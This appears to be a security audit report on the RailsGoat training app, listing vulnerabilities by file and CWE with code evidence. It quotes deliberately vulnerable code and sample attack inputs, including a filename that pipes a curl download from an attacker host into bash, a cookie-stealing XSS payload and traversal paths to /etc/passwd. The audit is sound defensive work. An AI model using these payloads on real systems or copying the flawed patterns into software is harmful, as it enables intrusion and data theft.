
## Dockerfile



### [LOW] Container Runs as Root User
- **File**: `Dockerfile:1`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never defines a non-root `USER`, so the final container image and all application processes run as UID 0. If the application is compromised through any other flaw, the attacker gains root privileges inside the container, increasing the impact of file access, volume access, and potential container escape in misconfigured or privileged environments.

## app/controllers/admin_controller.rb



### [CRITICAL] Broken access control via missing and bypassable admin authorization
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-863
- **Evidence**:
```
before_action :administrative, if: :admin_param, except: [:get_user]

def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
  arr = ["true", "false"]
  @admin_select = @user.admin ? arr : arr.reverse
end

def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization check is skipped entirely for `get_user`, and for the other admin actions it is skipped whenever the request contains `admin_id=1` because `admin_param` returns false. An attacker can therefore reach admin actions such as `get_all_users`, `analytics`, `update_user`, and `delete_user` without being an administrator by sending `admin_id=1`, and can access `get_user` without any admin check. This allows enumeration of users/admin status, viewing analytics, updating users, deleting users, and privilege escalation/account takeover.

### [CRITICAL] Mass assignment privilege escalation in update_user
- **File**: `app/controllers/admin_controller.rb:39`
- **CWE**: CWE-915
- **Evidence**:
```
def update_user
  user = User.find_by_id(params[:admin_id])
  if user
    # VULNERABILITY: Using params[:user] directly without strong parameters
    # This allows mass assignment of any user attribute including 'admin'
    # See wiki: Extras:-Mass-Assignment-Admin-Role.md
    user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
    user_params ||= params[:user]

    # Filter out password fields if blank to avoid validation errors
    filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

    user.update(filtered_params)
    user.save!
```
- **Explanation**: `params[:user]` is converted to an unfiltered hash with `to_unsafe_h` and passed directly to `update`, bypassing Rails strong parameters. An attacker who can reach the action, including via the authorization bypass by setting `admin_id=1`, can submit arbitrary user attributes such as `user[admin]=true`, `user[email]=attacker@example.com`, and `user[password]=...`, resulting in privilege escalation, account takeover, or modification of sensitive user fields.

## app/controllers/api/v1/mobile_controller.rb



### [CRITICAL] Missing authentication and user-agent authorization bypass
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306
- **Evidence**:
```
  skip_before_action :authenticated
  before_action :mobile_request?

  respond_to :json

  def show
    if params[:class]
      model = params[:class].classify.constantize
      respond_with model.find(params[:id]).to_json
    end
  end

  def index
    if params[:class]
      model = params[:class].classify.constantize
      respond_with model.all.to_json
    else
      respond_with nil.to_json
    end
  end

  private

  def mobile_request?
    if session[:mobile_param]
      session[:mobile_param] == "1"
    else
      request.user_agent =~ /ios|android/i
    end
  end
```
- **Explanation**: The controller explicitly skips the application's authentication callback and only checks whether the request appears to come from a mobile client. That check is fully client-controlled: an attacker can send `User-Agent: ios` or `User-Agent: android` and pass `mobile_request?`. Because the actions return ActiveRecord records, this exposes application data to unauthenticated attackers.

### [CRITICAL] Unsafe reflection via user-controlled constantize
- **File**: `app/controllers/api/v1/mobile_controller.rb:10`
- **CWE**: CWE-470
- **Evidence**:
```
    def show
      if params[:class]
        model = params[:class].classify.constantize
        respond_with model.find(params[:id]).to_json
      end
    end

    def index
      if params[:class]
        model = params[:class].classify.constantize
        respond_with model.all.to_json
      else
        respond_with nil.to_json
      end
    end
```
- **Explanation**: `params[:class]` is attacker-controlled and passed to `classify.constantize`, allowing arbitrary ActiveRecord model resolution. An attacker can request models such as `users`, `admins`, `sessions`, or other domain models and retrieve records without authorization. The `index` action calls `model.all.to_json`, which can dump entire tables, and the `show` action performs unauthenticated IDOR via `params[:id]`. Since `to_json` serializes model attributes by default, this can disclose sensitive data such as password hashes, tokens, PII, or internal identifiers.

## app/controllers/application_controller.rb



## app/controllers/benefit_forms_controller.rb



### [CRITICAL] Path traversal / arbitrary file read via user-controlled `send_file` path
- **File**: `app/controllers/benefit_forms_controller.rb:13`
- **CWE**: CWE-22
- **Evidence**:
```
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `download` action passes attacker-controlled `params[:name]` directly into an object that is then used as the file path for `send_file`. An attacker can set `params[:type]=String` and `params[:name]=../../config/master.key` or an absolute path such as `/etc/passwd`. `String.new(path)` produces a path string, and `send_file` will return arbitrary files readable by the application process, potentially exposing secrets, configuration files, source code, or system files.

### [HIGH] Unsafe constantize / arbitrary class instantiation
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```
file = params[:type].constantize.new(path)
```
- **Explanation**: `params[:type]` is fully attacker-controlled and is used with `String#constantize` to resolve an arbitrary Ruby constant, after which `.new` is called with attacker-controlled `path`. This enables unsafe reflection: an attacker can instantiate any available class that accepts one constructor argument, such as `String`, `File`, `Pathname`, or classes with side effects in their initializers. This can lead to arbitrary file access, denial of service, or other dangerous behavior depending on the selected class.

## app/controllers/password_resets_controller.rb



### [CRITICAL] Insecure deserialization of user-controlled input
- **File**: `app/controllers/password_resets_controller.rb`:6
- **CWE**: CWE-502
- **Evidence**:
```
    user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `reset_password` action is unauthenticated and deserializes attacker-controlled Base64 input using Ruby's `Marshal.load`. This can instantiate arbitrary objects and, through Ruby/Rails gadget chains, may lead to remote code execution. Even without RCE, an attacker can supply a crafted object that responds to `password=` and `save!`, allowing password changes and account takeover without a valid reset token.

### [CRITICAL] Predictable password reset token
- **File**: `app/controllers/password_resets_controller.rb`:47
- **CWE**: CWE-640
- **Evidence**:
```
  def generate_token(id, email)
    hash = Digest::MD5.hexdigest(email)
    "#{id}-#{hash}"
  end
```
- **Explanation**: Password reset tokens are deterministic values composed only of the user id and the MD5 hash of the email address. There is no server secret, nonce, or expiration. If an attacker knows or enumerates a target's email and user id, they can compute a valid token, pass `is_valid?`, and complete the password reset flow, resulting in account takeover. MD5 is also unsuitable for security-sensitive token generation.

### [HIGH] Reflected XSS in password reset flash message
- **File**: `app/controllers/password_resets_controller.rb`:36
- **CWE**: CWE-79
- **Evidence**:
```
      flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The `params[:email]` value is interpolated into a flash message and marked `html_safe`. When the flash is rendered in a view/layout, attacker-supplied HTML or JavaScript executes in the victim's browser. This can be used to hijack sessions, steal CSRF tokens, or perform actions as the victim.

### [LOW] User enumeration through password reset responses
- **File**: `app/controllers/password_resets_controller.rb`:32
- **CWE**: CWE-200
- **Evidence**:
```
    if @user && password_reset_mailer(@user)
      flash[:success] = "Password reset email sent to #{params[:email]}"
      redirect_to :login
    else
      flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
    end
```
- **Explanation**: The controller returns different responses depending on whether the submitted email corresponds to an existing user. Attackers can use this to enumerate valid account emails, which can support targeted phishing or assist attacks against the weak password reset token mechanism.

## app/controllers/pay_controller.rb



### [HIGH] Broken Access Control / Insecure Direct Object Reference
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```
pay = Pay.find_by_id(params[:id])
if pay.present? and pay.destroy
```
- **Explanation**: The `destroy` action loads a `Pay` record using only the user-supplied `params[:id]` and destroys it if it exists. There is no check that the record belongs to `current_user` or that the user is authorized to delete it. An authenticated attacker can enumerate or guess `Pay` record IDs and delete other users' payment/direct-deposit entries, causing unauthorized data destruction and potential financial or operational impact.

### [HIGH] Decryption Oracle / Arbitrary Ciphertext Decryption
- **File**: `app/controllers/pay_controller.rb:39`
- **CWE**: CWE-200
- **Evidence**:
```
decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
respond_to do |format|
  format.json { render json: {account_num: decrypted || "No Data" } }
end
```
- **Explanation**: The endpoint accepts an arbitrary encrypted value from the request and returns its decrypted plaintext. It does not verify that the ciphertext belongs to the current user or to any specific authorized record. If an attacker can obtain encrypted bank account numbers from another endpoint, logs, database exposure, or another user's data, this endpoint can be used as a decryption oracle to recover sensitive plaintext values.

## app/controllers/sessions_controller.rb



### [MEDIUM] Open redirect via user-controlled redirect URL
- **File**: `app/controllers/sessions_controller.rb:12`
- **CWE**: CWE-601
- **Evidence**:
```
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: An attacker can supply an absolute URL in the `url` parameter, such as `https://evil.example`. After a successful login, the application redirects the victim to that attacker-controlled URL. This can be used for phishing, credential harvesting, or bypassing redirect restrictions, especially when combined with the login flow.

## app/controllers/tutorials_controller.rb



## app/controllers/users_controller.rb



### [CRITICAL] SQL Injection via Interpolated User ID
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `user[id]` parameter is interpolated directly into a raw SQL condition. An authenticated attacker can submit a crafted value for `params[:user][:id]` to break out of the quoted SQL context and inject arbitrary SQL. This can allow unauthorized data access, data manipulation, or bypassing application-level controls depending on the database configuration.

### [CRITICAL] Mass Assignment Privilege Escalation in Signup
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```
user = User.new(user_params)

def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `user_params` uses `permit!`, which disables strong parameter protection and allows all submitted attributes to be assigned to the `User` model. During signup, an attacker can include sensitive attributes such as `admin=true` in the request body. Because the `User` model clearly supports an `admin` attribute, the newly created account can be granted administrative privileges immediately.

### [HIGH] Mass Assignment Allows Admin Attribute Update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```
user.update(user_params_without_password)

def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: The update action explicitly permits the `admin` attribute. Any authenticated user can submit `user[admin]=true` when updating their own account, causing the `admin` flag to be persisted by `user.update`. This allows privilege escalation from a normal user to an administrator.

### [CRITICAL] Broken Access Control / IDOR in User Update
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
```
- **Explanation**: The update action selects the target user from `params[:user][:id]` and never verifies that the target user is the same as `current_user`. An authenticated attacker can supply another user's ID and update that user's permitted attributes, including `admin` and `email`. If a password is also supplied and confirmed, the attacker can change the target user's password, resulting in account takeover and privilege escalation.

## app/controllers/work_info_controller.rb



### [HIGH] Insecure Direct Object Reference (IDOR) in user lookup
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```
    @user = User.find_by(id: params[:user_id])
    if !(@user) || @user.admin
      flash[:error] = "Sorry, no user with that user id exists"
      redirect_to home_dashboard_index_path
    end
```
- **Explanation**: The controller trusts the user-supplied `params[:user_id]` to select a `User` record and only rejects the request if the target user does not exist or is an admin. It does not verify that the authenticated current user is allowed to access the requested user’s work information. An attacker can enumerate or guess `user_id` values to view non-admin users’ work info, leading to unauthorized disclosure of potentially sensitive user data.

## app/models/benefits.rb



### [CRITICAL] Path Traversal Leading to Arbitrary File Write
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```
    full_file_name = "#{data_path}/#{file.original_filename}"
    f = File.open(full_file_name, "wb+")
    f.write file.read
    f.close
```
- **Explanation**: The uploaded file’s `original_filename` is directly interpolated into a filesystem path without validation or sanitization. An attacker can supply a filename containing path traversal sequences such as `../../config/database.yml` or `../../../../etc/cron.d/evil`, causing the application to write attacker-controlled file contents outside the intended `public/data` directory. This can lead to arbitrary file overwrite, application compromise, and potentially remote code execution depending on the writable destination.

### [CRITICAL] OS Command Injection in Backup Command
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
    silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `full_file_name` and `file.original_filename` are derived from attacker-supplied upload data and are interpolated directly into a shell command passed to `system`. An attacker can include shell metacharacters in the filename, such as `foo; touch /tmp/pwned` or `foo$(curl attacker.com/shell.sh | bash)`, causing arbitrary commands to be executed with the privileges of the Rails application process. This results in remote code execution.

## app/models/user.rb



### [HIGH] Insufficient password hashing with unsalted MD5
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-916
- **Evidence**:
```
    def hash_password
      if will_save_change_to_password?
        self.password = Digest::MD5.hexdigest(self.password)
      end
    end
```
- **Explanation**: Passwords are stored as unsalted MD5 hashes, and authentication also compares against `Digest::MD5.hexdigest(password)`. MD5 is cryptographically broken for password storage and extremely fast to brute-force, especially when unsalted. If the password hashes are exposed through a database leak or log disclosure, an attacker can offline-crack them and reuse recovered credentials to access user accounts.

### [LOW] User enumeration through authentication error message
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```
    raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: The authentication path returns a distinct error message for unknown email addresses versus incorrect passwords. If these exception messages are exposed to clients, rendered in error pages, or otherwise observable, an attacker can enumerate valid user accounts, enabling targeted phishing and credential-stuffing attacks.

## app/models/work_info.rb



### [MEDIUM] Sensitive data encryption not enforced by model
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
#before_save :encrypt_ssn

def encrypt_ssn
  aes = OpenSSL::Cipher.new(cipher_type)
  aes.encrypt
  aes.key = key[0..31]
  aes.iv = iv if iv != nil
  self.encrypted_ssn = aes.update(self.SSN) + aes.final
  self.SSN = nil
end
```
- **Explanation**: The callback that would encrypt the SSN is commented out, and the model does not otherwise enforce that `encrypt_ssn` runs before save. If callers create or update `WorkInfo` without manually invoking `encrypt_ssn`, the plaintext `SSN` can be persisted to the database. An attacker with database access, backup access, or access to logs containing model attributes could obtain sensitive SSN data.

### [MEDIUM] AES-CBC encryption without integrity protection
- **File**: `app/models/work_info.rb:26`
- **CWE**: CWE-327
- **Evidence**:
```
def decrypt_ssn
  aes = OpenSSL::Cipher.new(cipher_type)
  aes.decrypt
  aes.key = key[0..31]
  aes.iv = iv if iv != nil
  aes.update(self.encrypted_ssn) + aes.final
end
```
- **Explanation**: The implementation uses AES-256-CBC without an HMAC, AEAD tag, or other integrity check. CBC mode provides confidentiality but not authenticity. If an attacker can modify `encrypted_ssn` and observe differences in decryption success, padding errors, or timing, the CBC padding check in `aes.final` can be abused as a padding oracle to recover plaintext. Even without a full oracle, ciphertext malleability can allow controlled corruption of decrypted SSN values.

### [MEDIUM] Reused CBC IV for encryption
- **File**: `app/models/work_info.rb:36`
- **CWE**: CWE-329
- **Evidence**:
```
def iv
  raise "No IV for this User" unless self.key_management.try(:iv).present?
  self.key_management.iv
end

def encrypt_ssn
  aes = OpenSSL::Cipher.new(cipher_type)
  aes.encrypt
  aes.key = key[0..31]
  aes.iv = iv if iv != nil
  self.encrypted_ssn = aes.update(self.SSN) + aes.final
  self.SSN = nil
end
```
- **Explanation**: `encrypt_ssn` uses a stored per-user IV from `key_management` for every encryption operation under the global `KEY`. It does not generate a fresh random IV per encryption or store the IV alongside the ciphertext. Reusing the same IV with the same key in CBC mode makes encryption deterministic for the same plaintext, allowing an attacker to compare ciphertexts across `WorkInfo` records and infer that the same SSN was encrypted. Predictable or reused IVs also weaken CBC’s semantic security.

## app/views/layouts/shared/_header.html.erb



### [HIGH] Stored XSS via html_safe
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: The user-controlled `first_name` value is marked as HTML safe and rendered directly into the page. If an attacker can control or modify the `first_name` field, they can inject arbitrary HTML or JavaScript, such as `<script>document.location='https://attacker.example/?c='+document.cookie</script>`, resulting in XSS. This can lead to session theft, account takeover, or malicious actions performed in the victim's authenticated session.

## app/views/sessions/new.html.erb



### [HIGH] DOM-based Cross-Site Scripting via URL Hash Fragment
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```
<script>
  // support for multiple languages coming soon!
  try {
    var hashParam = location.hash.split("#")[1];
    if (hashParam) {
      var paramName = hashParam.split('=')[0];
      var paramValue = decodeURIComponent(hashParam.split('=')[1]);
      // VULNERABLE: Directly writing user input to DOM
      document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
    }
  } catch(err) {
    // Silently fail
  }
</script>
```
- **Explanation**: An attacker can craft a malicious URL containing a hash fragment such as `#lang=%3Cimg%20src%3Dx%20onerror%3Dalert(document.domain)%3E`. When a victim visits the page, the script reads the fragment from `location.hash`, decodes it, and writes it directly into the DOM with `document.write` without sanitization or encoding. This allows arbitrary JavaScript execution in the context of the application origin, enabling session/account takeover, phishing, credential theft, or malicious actions on behalf of the victim.

## config/initializers/constants.rb



### [HIGH] Hardcoded Security-Critical Secret in Source Code
- **File**: `config/initializers/constants.rb`:2
- **CWE**: CWE-798
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The access token salt is embedded directly in source code. If this value is used as a secret pepper, HMAC key, or token derivation secret, anyone with access to the repository or source disclosure can compute or forge tokens, bypass authentication or session integrity checks, and the value cannot be rotated without code changes.

### [MEDIUM] Hardcoded Initialization Vector
- **File**: `config/initializers/constants.rb`:4
- **CWE**: CWE-329
- **Evidence**:
```
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The initialization vector is hardcoded and therefore predictable. If this constant is used as an IV for block cipher modes such as CBC, an attacker can detect repeated plaintext prefixes across ciphertexts and may exploit chosen-plaintext scenarios that rely on IV unpredictability.

## config/initializers/key.rb



### [HIGH] Hardcoded Cryptographic Key
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798
- **Evidence**:
```
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A cryptographic key is hardcoded in source code and exposed to anyone with repository or source access. If this key is used for encryption, signing, or authentication, an attacker can decrypt protected data, forge signed values, or bypass authentication, leading to confidentiality and integrity loss.

## config/initializers/session_store.rb



### [MEDIUM] Session Cookie Missing HttpOnly Flag
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The application explicitly disables the `HttpOnly` flag on the Rails session cookie. If the application is vulnerable to any cross-site scripting (XSS) issue, JavaScript running in the victim’s browser can read the `_railsgoat_session` cookie and send it to an attacker, enabling session hijacking and account takeover.

## openshift-configs/Dockerfile



### [HIGH] Use of outdated and vulnerable Ruby base image
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 is an old, end-of-life release that no longer receives security patches and is affected by known Ruby/OpenSSL/runtime CVEs. An attacker who can reach the Ruby application or its dependencies may exploit unpatched flaws in the interpreter or bundled libraries to cause denial of service, information disclosure, or remote code execution inside the container.

### [MEDIUM] Container image runs with root privileges
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-250
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: The Dockerfile never defines a non-root `USER`, so the container process defaults to root. If the application is compromised, the attacker executes code as root inside the container, increasing the impact of the breach by allowing access to root-owned files, mounted secrets, and container escape techniques that rely on privileged kernel capabilities or host misconfiguration.
